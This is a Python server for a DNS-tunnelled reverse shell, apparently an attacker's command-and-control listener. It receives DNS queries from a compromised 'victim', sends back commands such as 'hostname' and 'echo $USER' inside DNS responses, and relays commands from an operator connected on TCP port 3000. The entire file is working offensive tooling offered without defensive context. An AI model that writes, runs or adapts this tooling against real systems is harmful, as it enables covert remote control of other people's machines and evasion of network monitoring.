import socket
from DNSQuery import DNSQuery
import logging

logging.basicConfig(level=logging.INFO)

host = '172.23.0.23'
port = 53

server_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
server_socket.bind((host, port))

logging.info(f"Listening on port {port} (UDP).")

hacker_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
hacker_socket.bind((host, 3000))
hacker_socket.listen(1)
hacker, _ = hacker_socket.accept()

try:
    while True:
        data, addr = server_socket.recvfrom(1024 * 10000000)
        logging.info(f"Receive {data} from {addr}")
        dnsquery = DNSQuery(data)
        if dnsquery.isHelloQuery():
            logging.info(f"New victim connected : {addr}.")
            hacker.send(f"You are now connected to the victim {addr}. Fetching its hostname ...\n".encode())
            dnsresponse = dnsquery.generateResponse("hostname".encode())
            server_socket.sendto(dnsresponse, addr)
            data, addr = server_socket.recvfrom(1024 * 10000000)
            logging.info(f"Receive {data} from {addr}")
            dnsquery = DNSQuery(data)
            hostname = dnsquery.extractPayload().strip('\n')
            hacker.send(f"... it is : {hostname}, and the username you are connected to is ...\n".encode())
            dnsresponse = dnsquery.generateResponse("echo $USER".encode())
            server_socket.sendto(dnsresponse, addr)
            data, addr = server_socket.recvfrom(1024 * 10000000)
            logging.info(f"Receive {data} from {addr}")
            dnsquery = DNSQuery(data)
            username = dnsquery.extractPayload().strip('\n')
            hacker.send(f"... {username}\n".encode())
            hacker.send(f"You now have a reverseshell :\n{username}@{hostname}:".encode())
            command = hacker.recv(1024 * 10000000)
            dnsresponse = dnsquery.generateResponse(command)
            server_socket.sendto(dnsresponse, addr)
        else:
            payload = dnsquery.extractPayload()
            hacker.send(f"{payload}{username}@{hostname}:".encode())
            command = hacker.recv(1024 * 10000000)
            dnsresponse = dnsquery.generateResponse(command)
            server_socket.sendto(dnsresponse, addr)

except KeyboardInterrupt:
    print("Server stoped.")

finally:
    server_socket.close()
    hacker.close()
    hacker_socket.close()